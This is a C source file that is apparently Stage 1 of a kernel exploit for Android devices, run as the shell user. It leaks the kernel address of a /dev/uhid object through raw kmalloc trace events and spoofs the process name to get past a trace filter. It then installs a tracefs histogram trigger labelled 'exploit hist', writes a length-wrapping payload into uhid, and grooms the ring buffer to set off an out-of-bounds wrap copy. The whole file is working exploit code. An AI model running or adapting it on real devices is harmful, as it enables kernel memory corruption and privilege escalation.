// SPDX-License-Identifier: MPL-2.0
// Copyright (C) 2026 UNNUM-769c88155844 research contributors
/* probe769c.c - UNNUM-769c88155844 (769c) synthetic-event long[] wrap: Stage 1 in-page test.
 *
 * Runs as shell (uid 2000). No cross-page write, no ring-buffer shrink, no PTE
 * spray.  It validates, on the real device:
 *   1) /dev/uhid object address leak via kmem:kmalloc raw event (trace_pipe_raw)
 *   2) synthetic event "cc769 long[] st" + enable_event warm-up
 *   3) hist var expression v=size+CONST (signed long) accepted for long[] stack
 *   4) rss_stat size measurement via hist file (size.hex)
 *   5) T=2000 padding (17*116 + 28) and in-page 128-byte wrap copy:
 *        event at ring 2000..2019, copy at ring 2020..2147 (phys 2036..2163)
 *   6) per_cpu stats alignment checks and trace text visibility
 *   7) full cleanup (triggers, synth event, kmalloc event, trace reset)
 *
 * All writes to synthetic_events and rss_stat/trigger use O_APPEND (">>").
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <sched.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <unistd.h>

#define TR          "/sys/kernel/tracing"
#define TRIG        TR "/events/kmem/rss_stat/trigger"
#define SYNTH       TR "/synthetic_events"
#define TRACE       TR "/trace"
#define TRACING_ON  TR "/tracing_on"
#define HIST        TR "/events/kmem/rss_stat/hist"
#define UHID        "/dev/uhid"

static int g_fail = 0;
static int g_cpu = 6;
static int g_pid = 0;
static int g_marker_fd = -1;
static int g_stats_fd = -1;
static int g_uhid_fd = -1;
static uint8_t *g_pool = NULL;
static size_t g_pool_off = 0;
static size_t g_pool_sz = 0;
static char g_mbuf[4096];

/* cleanup state */
static int g_synth_created = 0;
static int g_synth_enable_added = 0;
static int g_meas_hist_added = 0;
static int g_expl_hist_added = 0;
static char g_meas_hist[256];
static char g_expl_hist[512];
static char g_syn_name[32] = "cc769";
static char g_syn_def[64] = "cc769 long[] st";
static char g_action[64] = ".cc769($v)";

static void logmsg(const char *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    fputs("PROBE769C: ", stdout);
    vfprintf(stdout, fmt, ap);
    fputc('\n', stdout);
    fflush(stdout);
    va_end(ap);
}

static void check(int cond, const char *name) {
    if (cond) {
        logmsg("CHECK PASS %s", name);
    } else {
        logmsg("CHECK FAIL %s", name);
        g_fail++;
    }
}

static int write_append(const char *path, const char *s) {
    int fd = open(path, O_WRONLY | O_APPEND);
    if (fd < 0) {
        logmsg("open_append %s failed: %s", path, strerror(errno));
        return -1;
    }
    ssize_t n = write(fd, s, strlen(s));
    int e = errno;
    close(fd);
    if (n != (ssize_t)strlen(s)) {
        logmsg("write_append %s rc=%zd errno=%d (%s)", path, n, e, strerror(e));
        return -1;
    }
    return 0;
}

static int write_plain(const char *path, const char *s) {
    int fd = open(path, O_WRONLY | O_TRUNC);
    if (fd < 0) {
        logmsg("open_plain %s failed: %s", path, strerror(errno));
        return -1;
    }
    ssize_t n = write(fd, s, strlen(s));
    int e = errno;
    close(fd);
    if (n != (ssize_t)strlen(s)) {
        logmsg("write_plain %s rc=%zd errno=%d (%s)", path, n, e, strerror(e));
        return -1;
    }
    return 0;
}

static int reset_trace(void) {
    int fd = open(TRACE, O_WRONLY | O_TRUNC);
    if (fd < 0) {
        logmsg("reset_trace open failed: %s", strerror(errno));
        return -1;
    }
    close(fd);
    return 0;
}

static int read_file(const char *path, char *buf, size_t sz) {
    int fd = open(path, O_RDONLY);
    if (fd < 0)
        return -1;
    ssize_t n = read(fd, buf, sz - 1);
    int e = errno;
    close(fd);
    if (n < 0) {
        errno = e;
        return -1;
    }
    buf[n] = 0;
    return (int)n;
}

static int read_stats(long *entries, long *bytes) {
    char buf[1024];
    ssize_t n = pread(g_stats_fd, buf, sizeof(buf) - 1, 0);
    if (n <= 0)
        return -1;
    buf[n] = 0;
    *entries = -1;
    *bytes = -1;
    char *p = strstr(buf, "entries:");
    if (p)
        *entries = strtol(p + 8, NULL, 10);
    p = strstr(buf, "bytes:");
    if (p)
        *bytes = strtol(p + 6, NULL, 10);
    return (*entries >= 0 && *bytes >= 0) ? 0 : -1;
}

static int pool_init(void) {
    g_pool_sz = 1 << 20; /* 256 pages */
    g_pool = mmap(NULL, g_pool_sz, PROT_READ | PROT_WRITE,
                  MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (g_pool == MAP_FAILED) {
        g_pool = NULL;
        return -1;
    }
    g_pool_off = 0;
    return 0;
}

/* write-fault a fresh anonymous page: exactly +1 MM_ANONPAGES, one rss_stat event */
static int fault_page(void) {
    if (!g_pool || g_pool_off + 4096 > g_pool_sz)
        return -1;
    volatile uint8_t *p = g_pool + g_pool_off;
    g_pool_off += 4096;
    *p = 0x5a;
    return 0;
}

static int pin_cpu(int cpu) {
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    if (sched_setaffinity(0, sizeof(set), &set) != 0) {
        logmsg("sched_setaffinity(%d) failed: %s", cpu, strerror(errno));
        return -1;
    }
    return 0;
}

static uint64_t parse_hist_size_max(void) {
    static char buf[16384];
    if (read_file(HIST, buf, sizeof(buf)) < 0)
        return 0;
    uint64_t best = 0;
    char *p = buf;
    while ((p = strstr(p, "{ size:")) != NULL) {
        p += 7;
        while (*p == ' ')
            p++;
        char *end = NULL;
        unsigned long long v = strtoull(p, &end, 16);
        if (end != p && v > best)
            best = (uint64_t)v;
        if (end == p)
            p++;
        else
            p = end;
    }
    return best;
}

static int hist_has_pid_key(int pid) {
    static char buf[16384];
    if (read_file(HIST, buf, sizeof(buf)) < 0)
        return 0;
    char *p = buf;
    while ((p = strstr(p, "{ common_pid:")) != NULL) {
        p += 14;
        while (*p == ' ')
            p++;
        char *end = NULL;
        long v = strtol(p, &end, 10);
        if (end != p && v == pid)
            return 1;
        if (end == p)
            p++;
        else
            p = end;
    }
    return 0;
}

static void hexdump(const uint8_t *p, size_t n, char *out, size_t outsz) {
    size_t o = 0;
    for (size_t i = 0; i < n && o + 4 < outsz; i++)
        o += snprintf(out + o, outsz - o, "%02x", p[i]);
    out[o] = 0;
}

/* Parse raw ring-buffer page bytes (trace_pipe_raw) for a kmalloc event with
 * bytes_req == 9232 and bytes_alloc == 16384 (uhid_device kzalloc).
 * Field offsets from the event's format: call_site@8, ptr@16, bytes_req@24,
 * bytes_alloc@32 (relative to the trace_entry start). */
static uint64_t parse_raw_kmalloc(const uint8_t *raw, size_t len,
                                  uint64_t *call_site_out, uint64_t *alloc_out) {
    /* trace_pipe_raw returns the buffer_data_page: time_stamp@0, commit@8,
     * data[]@16; events start at offset 16. */
    size_t off = 16;
    uint64_t found = 0;
    while (off + 4 <= len) {
        uint32_t hdr;
        memcpy(&hdr, raw + off, 4);
        unsigned tl = hdr & 0x1f;
        unsigned td = hdr >> 5;
        size_t evlen = 0, data_off = 0;
        if (tl == 0) {
            if (off + 8 > len)
                break;
            uint32_t dlen;
            memcpy(&dlen, raw + off + 4, 4);
            evlen = (size_t)dlen + 4;
            data_off = 8;
            if (evlen < 8 || evlen > len - off)
                break;
        } else if (tl <= 28) {
            evlen = (size_t)tl * 4 + 4;
            data_off = 4;
            if (evlen > len - off)
                break;
        } else if (tl == 29) { /* RINGBUF_TYPE_PADDING */
            if (td == 0)
                break;
            if (off + 8 > len)
                break;
            uint32_t dlen;
            memcpy(&dlen, raw + off + 4, 4);
            evlen = (size_t)dlen + 4;
            if (evlen < 8 || evlen > len - off)
                break;
            off += evlen;
            continue;
        } else if (tl == 30) { /* TIME_EXTEND */
            if (off + 4 > len)
                break;
            off += 4;
            continue;
        } else if (tl == 31) { /* TIME_STAMP */
            if (off + 8 > len)
                break;
            off += 8;
            continue;
        } else {
            break;
        }
        const uint8_t *p = raw + off + data_off;
        size_t plen = evlen - data_off;
        if (plen >= 40) {
            uint16_t type;
            memcpy(&type, p, 2);
            uint64_t call_site, ptr, req, alloc;
            memcpy(&call_site, p + 8, 8);
            memcpy(&ptr, p + 16, 8);
            memcpy(&req, p + 24, 8);
            memcpy(&alloc, p + 32, 8);
            (void)type;
            if (req == 9232 && alloc == 16384 && (ptr >> 48) == 0xffff) {
                found = ptr;
                if (call_site_out)
                    *call_site_out = call_site;
                if (alloc_out)
                    *alloc_out = alloc;
            }
        }
        off += evlen;
    }
    return found;
}

static int leak_uhid_addr(uint64_t *out_input_buf, uint64_t *out_obj) {
    char path[128];
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", g_cpu);
    uint64_t ptr = 0;
    uint64_t call_site = 0, alloc = 0;

    for (int attempt = 0; attempt < 3 && !ptr; attempt++) {
        if (reset_trace() != 0)
            return -1;
        if (write_plain(TRACING_ON, "1") != 0)
            return -1;
        int fd = open(UHID, O_RDWR);
        if (fd < 0) {
            write_plain(TRACING_ON, "0");
            logmsg("open %s failed: %s", UHID, strerror(errno));
            return -1;
        }
        write_plain(TRACING_ON, "0");

        int rfd = open(path, O_RDONLY | O_NONBLOCK);
        if (rfd < 0) {
            logmsg("open %s failed: %s", path, strerror(errno));
            close(fd);
            return -1;
        }
        uint8_t raw[4096];
        ssize_t n = read(rfd, raw, sizeof(raw));
        int e = errno;
        close(rfd);
        if (n <= 0) {
            logmsg("raw read attempt %d: rc=%zd errno=%d (%s)", attempt, n, e,
                   strerror(e));
            close(fd);
            usleep(10000);
            continue;
        }
        ptr = parse_raw_kmalloc(raw, (size_t)n, &call_site, &alloc);
        logmsg("raw read attempt %d: n=%zd found=%d ptr=0x%llx call_site=0x%llx",
               attempt, n, ptr != 0, (unsigned long long)ptr,
               (unsigned long long)call_site);
        if (!ptr) {
            char hx[200];
            hexdump(raw, 24, hx, sizeof(hx));
            logmsg("raw head: %s", hx);
            /* walk and dump first events (page header 16 bytes, commit@8) */
            uint64_t commit = 0; memcpy(&commit, raw + 8, 8);
            logmsg("raw commit=%llu", (unsigned long long)commit);
            size_t off = 16; int evn = 0;
            while (off + 4 <= (size_t)n && evn < 24) {
                uint32_t hdr; memcpy(&hdr, raw + off, 4);
                unsigned tl = hdr & 0x1f, td = hdr >> 5;
                size_t evlen, doff;
                if (tl == 0) {
                    if (off + 8 > (size_t)n) break;
                    uint32_t dl; memcpy(&dl, raw + off + 4, 4);
                    evlen = (size_t)dl + 4; doff = 8;
                    if (evlen < 8 || evlen > (size_t)n - off) { logmsg("ev@%zu bad large dl=%u", off, dl); break; }
                } else if (tl <= 28) {
                    evlen = (size_t)tl * 4 + 4; doff = 4;
                    if (evlen > (size_t)n - off) { logmsg("ev@%zu bad small tl=%u", off, tl); break; }
                } else if (tl == 29) {
                    if (td == 0) { logmsg("ev@%zu null padding", off); break; }
                    uint32_t dl; memcpy(&dl, raw + off + 4, 4);
                    evlen = (size_t)dl + 4;
                    if (evlen < 8 || evlen > (size_t)n - off) break;
                    off += evlen; continue;
                } else if (tl == 30) { off += 4; continue; }
                else if (tl == 31) { off += 8; continue; }
                else break;
                const uint8_t *p = raw + off + doff;
                size_t plen = evlen - doff;
                uint16_t type = 0; uint64_t cs = 0, pp = 0, rq = 0, al = 0;
                if (plen >= 8) {
                    memcpy(&type, p, 2);
                    if (plen >= 56) {
                        memcpy(&cs, p + 8, 8); memcpy(&pp, p + 16, 8);
                        memcpy(&rq, p + 24, 8); memcpy(&al, p + 32, 8);
                    }
                }
                logmsg("ev%d off=%zu tl=%u len=%zu doff=%zu type=%u cs=0x%llx ptr=0x%llx req=%llu alloc=%llu",
                       evn, off, tl, evlen, doff, type,
                       (unsigned long long)cs, (unsigned long long)pp,
                       (unsigned long long)rq, (unsigned long long)al);
                evn++;
                off += evlen;
            }
        }
        if (ptr) {
            /* keep the fd whose object address we just parsed */
            if (g_uhid_fd >= 0)
                close(g_uhid_fd);
            g_uhid_fd = fd;
        } else {
            close(fd);
        }
    }
    if (!ptr)
        return -1;
    *out_obj = ptr;
    *out_input_buf = ptr + 72; /* struct uhid_device.input_buf @ +72 (BTF) */
    (void)alloc;
    return 0;
}

static int pad_write(int cnt) {
    ssize_t n = write(g_marker_fd, g_mbuf, (size_t)cnt);
    if (n != cnt) {
        logmsg("marker write cnt=%d rc=%zd errno=%d (%s)", cnt, n, errno,
               strerror(errno));
        return -1;
    }
    return 0;
}

/* Fully unregister the kmem:kmalloc tracepoint after a soft-mode enable.
 * Works whether or not the enable_event trigger fired. */
static void disable_kmalloc_event(void) {
    write_append(TRIG, "!enable_event:kmem:kmalloc");
    write_append(TRIG, "disable_event:kmem:kmalloc");
    fault_page(); /* set SOFT_DISABLED on kmalloc via the trigger */
    write_append(TRIG, "!disable_event:kmem:kmalloc"); /* unregisters target */
}

static void cleanup(void) {
    logmsg("cleanup: start");
    write_plain(TRACING_ON, "0");
    if (g_expl_hist_added) {
        char s[600];
        snprintf(s, sizeof(s), "!%s", g_expl_hist);
        write_append(TRIG, s);
        g_expl_hist_added = 0;
    }
    if (g_meas_hist_added) {
        char s[300];
        snprintf(s, sizeof(s), "!%s", g_meas_hist);
        write_append(TRIG, s);
        g_meas_hist_added = 0;
    }
    if (g_synth_enable_added) {
        char ee[128];
        snprintf(ee, sizeof(ee), "!enable_event:synthetic:%s", g_syn_name);
        write_append(TRIG, ee);
        g_synth_enable_added = 0;
        /* synth was soft-enabled and its SOFT_DISABLED was cleared by the
         * warm-up; use disable_event to set SOFT_DISABLED, then remove it so
         * the target event gets unregistered (ENABLED cleared). */
        snprintf(ee, sizeof(ee), "disable_event:synthetic:%s", g_syn_name);
        write_append(TRIG, ee);
        fault_page();
        snprintf(ee, sizeof(ee), "!disable_event:synthetic:%s", g_syn_name);
        write_append(TRIG, ee);
    }
    if (g_synth_created) {
        char ee[64];
        snprintf(ee, sizeof(ee), "!%s", g_syn_name);
        write_append(SYNTH, ee);
        g_synth_created = 0;
    }
    reset_trace();
    if (g_uhid_fd >= 0) {
        close(g_uhid_fd);
        g_uhid_fd = -1;
    }
    logmsg("cleanup: done");
}

static int stage0_precheck(void) {
    char buf[4096];
    int ok = 1;
    if (read_file(TRACING_ON, buf, sizeof(buf)) < 0 || atoi(buf) != 0) {
        logmsg("PRECHECK tracing_on != 0");
        ok = 0;
    }
    if (read_file(SYNTH, buf, sizeof(buf)) < 0 || buf[0] != '\0') {
        logmsg("PRECHECK synthetic_events not empty: [%s]", buf);
        ok = 0;
    }
    if (read_file(TRIG, buf, sizeof(buf)) < 0 ||
        strstr(buf, "hist:") || strstr(buf, "enable_event:") ||
        strstr(buf, "disable_event:")) {
        logmsg("PRECHECK rss_stat trigger has active triggers: [%s]", buf);
        ok = 0;
    }
    if (read_file(TR "/events/kmem/rss_stat/enable", buf, sizeof(buf)) < 0 ||
        atoi(buf) != 0) {
        logmsg("PRECHECK rss_stat enable != 0");
        ok = 0;
    }
    if (read_file(TR "/options/overwrite", buf, sizeof(buf)) < 0 ||
        atoi(buf) != 1) {
        logmsg("PRECHECK overwrite != 1");
        ok = 0;
    }
    if (read_file(TR "/buffer_size_kb", buf, sizeof(buf)) < 0 ||
        atoi(buf) != 16387) {
        logmsg("PRECHECK buffer_size_kb != 16387: [%s]", buf);
        ok = 0;
    }
    if (!ok)
        return -1;
    logmsg("PRECHECK ok (tracing_on=0 synth=[] trigger empty enable=0 overwrite=1 buffer=16387)");
    return 0;
}

static void __attribute__((noinline)) touch_stack(int depth) {
    volatile char buf[4096];
    buf[0] = (char)depth;
    buf[4095] = (char)depth;
    if (depth > 0)
        touch_stack(depth - 1);
}

int main(int argc, char **argv) {
    (void)argc;
    (void)argv;
    int opt_nomarker = 0, opt_rawdump = 0, opt_vardump = 0, opt_peek = 0;
    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "nomarker") == 0) opt_nomarker = 1;
        if (strcmp(argv[i], "rawdump") == 0) opt_rawdump = 1;
        if (strcmp(argv[i], "vardump") == 0) opt_vardump = 1;
        if (strcmp(argv[i], "peek") == 0) opt_peek = 1;
    }
    if (opt_vardump) {
        snprintf(g_syn_name, sizeof(g_syn_name), "ccd");
        snprintf(g_syn_def, sizeof(g_syn_def), "ccd long val");
        snprintf(g_action, sizeof(g_action), ".ccd($v)");
    }
    if (opt_peek) {
        snprintf(g_syn_name, sizeof(g_syn_name), "ccp");
        snprintf(g_syn_def, sizeof(g_syn_def), "ccp long a;long b");
        snprintf(g_action, sizeof(g_action), ".ccp($v,$v2)");
    }
    g_pid = (int)syscall(SYS_gettid);
    /* The kmem:kmalloc event carries a leftover filter "comm == bpfprobe"
     * (set by earlier research tools). Match it from inside this process
     * without touching tracefs state (kmalloc/filter is root-only). */
    if (prctl(PR_SET_NAME, "bpfprobe", 0, 0, 0) != 0)
        logmsg("prctl(PR_SET_NAME) failed: %s", strerror(errno));
    {
        char comm[17] = {0};
        prctl(PR_GET_NAME, comm, 0, 0, 0);
        logmsg("start tid=%d uid=%d comm=%s", g_pid, (int)getuid(), comm);
    }

    if (stage0_precheck() != 0) {
        logmsg("ABORT precheck failed");
        return 2;
    }
    if (pin_cpu(g_cpu) != 0) {
        logmsg("ABORT pin cpu failed");
        return 2;
    }
    {
        int c = sched_getcpu();
        logmsg("pinned cpu=%d (getcpu=%d)", g_cpu, c);
        if (c != g_cpu) {
            logmsg("ABORT not on target cpu");
            return 2;
        }
    }
    if (pool_init() != 0) {
        logmsg("ABORT pool mmap failed");
        return 2;
    }
    memset(g_mbuf, 'A', sizeof(g_mbuf));
    /* pre-touch stack (64KB) so no stack page fault can happen between the
     * rss_stat size measurement and the trigger fault */
    touch_stack(16);

    g_marker_fd = open(TR "/trace_marker", O_WRONLY);
    if (g_marker_fd < 0) {
        logmsg("ABORT open trace_marker: %s", strerror(errno));
        return 2;
    }
    {
        char p[128];
        snprintf(p, sizeof(p), TR "/per_cpu/cpu%d/stats", g_cpu);
        g_stats_fd = open(p, O_RDONLY);
        if (g_stats_fd < 0) {
            logmsg("ABORT open stats: %s", strerror(errno));
            return 2;
        }
    }

    /* dry run of the critical-path helpers (tracing_on=0: no ring writes) */
    {
        long e = 0, b = 0;
        write_plain(TRACING_ON, "0");
        write(g_marker_fd, g_mbuf, 94);
        read_stats(&e, &b);
        logmsg("dry-run stats entries=%ld bytes=%ld", e, b);
    }

    /* ---------- 1) uhid address leak via kmem:kmalloc raw ---------- */
    logmsg("phase1: kmalloc leak");
    reset_trace();
    if (write_append(TRIG, "enable_event:kmem:kmalloc") != 0) {
        logmsg("ABORT add enable_event:kmem:kmalloc failed");
        cleanup();
        return 3;
    }
    if (fault_page() != 0) { /* warm-up: clears kmalloc SOFT_DISABLED */
        logmsg("ABORT fault failed");
        cleanup();
        return 3;
    }
    uint64_t obj = 0, input_buf = 0;
    if (leak_uhid_addr(&input_buf, &obj) != 0) {
        logmsg("ABORT kmalloc leak failed");
        disable_kmalloc_event();
        cleanup();
        return 3;
    }
    logmsg("uhid obj=0x%llx input_buf=0x%llx",
           (unsigned long long)obj, (unsigned long long)input_buf);
    check((input_buf >> 48) == 0xffff, "uhid_input_buf_kernel_ptr");
    /* disable kmalloc cleanly */
    disable_kmalloc_event();

    /* ---------- 2) synthetic event + enable_event + warm-up ---------- */
    logmsg("phase2: synth event setup");
    if (write_append(SYNTH, g_syn_def) != 0) {
        logmsg("ABORT synth create failed");
        cleanup();
        return 4;
    }
    g_synth_created = 1;
    {
        char sb[512];
        read_file(SYNTH, sb, sizeof(sb));
        logmsg("synthetic_events=[%s]", sb);
        check(strstr(sb, g_syn_name) != NULL, "synth_created");
        if (!strstr(sb, g_syn_name)) {
            cleanup();
            return 4;
        }
    }
    {
        char ee[128];
        snprintf(ee, sizeof(ee), "enable_event:synthetic:%s", g_syn_name);
        if (write_append(TRIG, ee) != 0) {
            logmsg("ABORT enable_event synth failed");
            cleanup();
            return 4;
        }
    }
    g_synth_enable_added = 1;
    if (fault_page() != 0) { /* warm-up: clears synth SOFT_DISABLED */
        logmsg("ABORT warm-up fault failed");
        cleanup();
        return 4;
    }

    /* ---------- 3-5) measure + arm + trigger (retry on size mismatch) ---------- */
    uint64_t S_next = 0, CONST = 0;
    int trig_ok = 0;
    for (int attempt = 0; attempt < 3 && !trig_ok; attempt++) {
        logmsg("phase3: measure rss_stat size (attempt %d)", attempt);
        snprintf(g_meas_hist, sizeof(g_meas_hist),
                 "hist:keys=size.hex if common_pid == %d && member == 1", g_pid);
        if (write_append(TRIG, g_meas_hist) != 0) {
            logmsg("ABORT measurement hist failed");
            cleanup();
            return 5;
        }
        g_meas_hist_added = 1;
        if (fault_page() != 0) {
            logmsg("ABORT measurement fault failed");
            cleanup();
            return 5;
        }
        uint64_t S_m = parse_hist_size_max();
        logmsg("S_m=0x%llx", (unsigned long long)S_m);
        check(S_m != 0 && (S_m & 0xfff) == 0, "size_measure_ok");
        {
            char s[300];
            snprintf(s, sizeof(s), "!%s", g_meas_hist);
            write_append(TRIG, s);
            g_meas_hist_added = 0;
        }
        if (S_m == 0) {
            cleanup();
            return 5;
        }
        S_next = S_m + 0x1000;
        CONST = input_buf - S_next;
        if (opt_peek) {
            snprintf(g_expl_hist, sizeof(g_expl_hist),
                     "hist:keys=common_pid:v=size+0x%llx:v2=size+0x%llx:onmatch(kmem.rss_stat)%s"
                     " if common_pid == %d && member == 1 && size == 0x%llx",
                     (unsigned long long)CONST, (unsigned long long)(CONST + 8),
                     g_action, g_pid, (unsigned long long)S_next);
        } else {
            snprintf(g_expl_hist, sizeof(g_expl_hist),
                     "hist:keys=common_pid:v=size+0x%llx:onmatch(kmem.rss_stat)%s"
                     " if common_pid == %d && member == 1 && size == 0x%llx",
                     (unsigned long long)CONST, g_action, g_pid,
                     (unsigned long long)S_next);
        }
        logmsg("S_next=0x%llx CONST=0x%llx", (unsigned long long)S_next,
               (unsigned long long)CONST);
        logmsg("exploit hist: %s", g_expl_hist);
        if (write_append(TRIG, g_expl_hist) != 0) {
            logmsg("ABORT exploit hist write failed");
            cleanup();
            return 6;
        }
        g_expl_hist_added = 1;
        {
            static char tb[4096];
            read_file(TRIG, tb, sizeof(tb));
            check(strstr(tb, g_action) != NULL, "exploit_hist_registered");
            if (!strstr(tb, g_action)) {
                logmsg("trigger file now: [%s]", tb);
                cleanup();
                return 6;
            }
        }

        /* payload into uhid input_buf */
        logmsg("phase4: uhid payload");
        {
            uint64_t pl[16];
            pl[0] = 0x41414141ffffffffULL; /* low32 = 0xffffffff -> len wrap */
            for (int i = 1; i < 16; i++)
                pl[i] = 0x1111111100000000ULL + (uint64_t)i; /* nonzero */
            ssize_t wn = write(g_uhid_fd, pl, 128);
            logmsg("uhid write(128) rc=%zd errno=%d (%s) [expect -1 EOPNOTSUPP]",
                   wn, errno, strerror(errno));
            check(wn == -1 && errno == EOPNOTSUPP, "uhid_payload_written");
        }

        /* critical window: T=2000, in-page wrap */
        logmsg("phase5: critical window T=2000");
        long e = -1, b = -1;
        if (reset_trace() != 0 || write_plain(TRACING_ON, "1") != 0) {
            logmsg("ABORT reset/tracing_on failed");
            cleanup();
            return 7;
        }
        int padfail = 0;
        for (int i = 0; i < 17 && !padfail; i++) {
            if (pad_write(94) != 0)
                padfail = 1;
        }
        if (!padfail && pad_write(3) != 0) /* 28 bytes: 17*116 + 28 = 2000 */
            padfail = 1;
        if (padfail) {
            write_plain(TRACING_ON, "0");
            cleanup();
            return 7;
        }
        read_stats(&e, &b);
        logmsg("pre-trigger stats entries=%ld bytes=%ld (expect 18/2000)", e, b);
        if (!(e == 18 && b == 2000)) {
            write_plain(TRACING_ON, "0");
            logmsg("pre-trigger stats mismatch, retry");
            char s[600];
            snprintf(s, sizeof(s), "!%s", g_expl_hist);
            write_append(TRIG, s);
            g_expl_hist_added = 0;
            continue;
        }
        check(1, "pre_trigger_stats_18_2000");
        if (fault_page() != 0) {
            logmsg("ABORT trigger fault failed");
            write_plain(TRACING_ON, "0");
            cleanup();
            return 7;
        }
        write_plain(TRACING_ON, "0");
        long e2 = -1, b2 = -1;
        read_stats(&e2, &b2);
        long exp_b2 = opt_peek ? 2028 : 2020;
        logmsg("post-trigger stats entries=%ld bytes=%ld (expect 19/%ld)", e2, b2, exp_b2);
        if (e2 == 19 && b2 == exp_b2) {
            trig_ok = 1;
            check(1, "post_trigger_stats_19_2020");
            check(hist_has_pid_key(g_pid), "hist_entry_common_pid");
        } else if (e2 == 18 && b2 == 2000) {
            logmsg("no synth event (size mismatch), retry with fresh measurement");
            char s[600];
            snprintf(s, sizeof(s), "!%s", g_expl_hist);
            write_append(TRIG, s);
            g_expl_hist_added = 0;
            continue;
        } else {
            logmsg("unexpected post-trigger stats, abort");
            check(0, "post_trigger_stats_19_2020");
            break;
        }
    }
    if (!trig_ok) {
        logmsg("ABORT trigger not ok");
        cleanup();
        return 7;
    }
    if (!opt_nomarker) {
        long e3 = -1, b3 = -1;
        long exp_b3 = (opt_peek ? 2028 : 2020) + 116;
        write_plain(TRACING_ON, "1");
        pad_write(94);
        write_plain(TRACING_ON, "0");
        read_stats(&e3, &b3);
        logmsg("post-marker stats entries=%ld bytes=%ld (expect 20/%ld)", e3, b3, exp_b3);
        check(e3 == 20 && b3 == exp_b3, "post_marker_stats");
    }

    /* ---------- 5b) raw page dump (diagnostic) ---------- */
    if (opt_rawdump) {
        char rp[128];
        snprintf(rp, sizeof(rp), TR "/per_cpu/cpu%d/trace_pipe_raw", g_cpu);
        int rfd = open(rp, O_RDONLY | O_NONBLOCK);
        if (rfd >= 0) {
            uint8_t raw[4096];
            ssize_t rn = read(rfd, raw, sizeof(raw));
            close(rfd);
            logmsg("rawdump n=%zd", rn);
            if (rn >= 4096) {
                int dfd = open("/data/local/tmp/probe769c_raw.bin",
                               O_WRONLY | O_TRUNC | O_CREAT, 0644);
                if (dfd >= 0) { write(dfd, raw, 4096); close(dfd); }
                uint64_t commit = 0; memcpy(&commit, raw + 8, 8);
                logmsg("rawdump commit=%llu", (unsigned long long)commit);
                for (size_t o = 1840; o < 2176; o += 32) {
                    char hx[200]; hexdump(raw + o, 32, hx, sizeof(hx));
                    logmsg("raw[%zu]: %s", o, hx);
                }
            }
        } else {
            logmsg("rawdump open failed: %s", strerror(errno));
        }
    }

    /* ---------- 6) read trace text (safe: copy is in-page) ---------- */
    logmsg("phase6: trace text");
    {
        static char tb[65536];
        int n = 0;
        {
            /* trace file read returns at most ~PAGE_SIZE per call (trace_seq
             * buffer); loop until EOF or buffer full */
            int tfd = open(TRACE, O_RDONLY);
            if (tfd >= 0) {
                while (n < (int)sizeof(tb) - 1) {
                    ssize_t r = read(tfd, tb + n, sizeof(tb) - 1 - (size_t)n);
                    if (r <= 0)
                        break;
                    n += (int)r;
                }
                close(tfd);
                tb[n] = 0;
            }
        }
        logmsg("trace read n=%d", n);
        {
            int dfd = open("/data/local/tmp/probe769c_trace.txt", O_WRONLY | O_TRUNC | O_CREAT, 0644);
            if (dfd >= 0) { if (n > 0) write(dfd, tb, (size_t)n); close(dfd); }
        }
        logmsg("trace has: %s=%d STACK=%d print=%d", g_syn_name, strstr(tb, g_syn_name) != NULL,
               strstr(tb, "STACK") != NULL, strstr(tb, "print:") != NULL);
        char pat[64];
        snprintf(pat, sizeof(pat), "%s:", g_syn_name);
        char *p = strstr(tb, pat);
        check(p != NULL, "trace_has_synth");
        if (p) {
            char *nl = strchr(p, '\n');
            int len = nl ? (int)(nl - p) : (int)strlen(p);
            logmsg("cc769 line len=%d", len);
            /* print the first 80 chars safely (hex-escape non-printables) */
            char out[400];
            int o = 0;
            for (int i = 0; i < len && i < 70 && o < 380; i++) {
                unsigned char c = (unsigned char)p[i];
                if (c >= 32 && c < 127)
                    out[o++] = (char)c;
                else
                    o += snprintf(out + o, sizeof(out) - o, "\\x%02x", c);
            }
            out[o] = 0;
            logmsg("cc769 line head: %s", out);
        }
    }

    /* ---------- 7) cleanup ---------- */
    cleanup();

    /* ---------- 8) post-cleanup verification (as shell) ---------- */
    {
        char buf[4096];
        int ok = 1;
        read_file(TRACING_ON, buf, sizeof(buf));
        check(atoi(buf) == 0, "post_tracing_on_0");
        read_file(SYNTH, buf, sizeof(buf));
        check(buf[0] == '\0', "post_synth_empty");
        if (buf[0] != '\0')
            ok = 0;
        read_file(TRIG, buf, sizeof(buf));
        check(strstr(buf, "hist:") == NULL && strstr(buf, "enable_event:") == NULL &&
                  strstr(buf, "disable_event:") == NULL,
              "post_trigger_empty");
        if (strstr(buf, "hist:") || strstr(buf, "enable_event:") ||
            strstr(buf, "disable_event:")) {
            logmsg("trigger after cleanup: [%s]", buf);
            ok = 0;
        }
        read_file(TR "/buffer_size_kb", buf, sizeof(buf));
        check(atoi(buf) == 16387, "post_buffer_size_kb_16387");
        (void)ok;
    }

    logmsg("RESULT fail_count=%d", g_fail);
    return g_fail ? 1 : 0;
}
